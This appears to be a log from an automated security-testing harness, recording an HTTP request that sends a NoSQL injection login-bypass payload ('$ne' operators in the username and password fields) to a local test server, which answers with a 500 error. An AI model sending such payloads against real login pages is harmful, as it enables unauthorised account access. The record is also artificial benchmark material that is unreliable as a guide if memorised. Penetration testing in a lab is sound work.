# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: nosql_injection_login
- **Call ID**: 3KXUn7FUa4HFRP8Jdv69cHh4FUi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":{"$ne":""},"password":{"$ne":""}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (272 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 45

{"username":{"$ne":""},"password":{"$ne":""}}
[info] remote 127.0.0.1:5003 is open
[info] dns: 161ns, connect: 189.727µs, server: 23.335209ms, total: 34.305825ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:272] saved to /home/djx/yakit-projects/temp/http-request-1492412749.txt
[info] response packet [size:458] saved to /home/djx/yakit-projects/temp/http-response-1777121592.txt
[info] response packet (458 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 07 Dec 2026 07:26:10 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
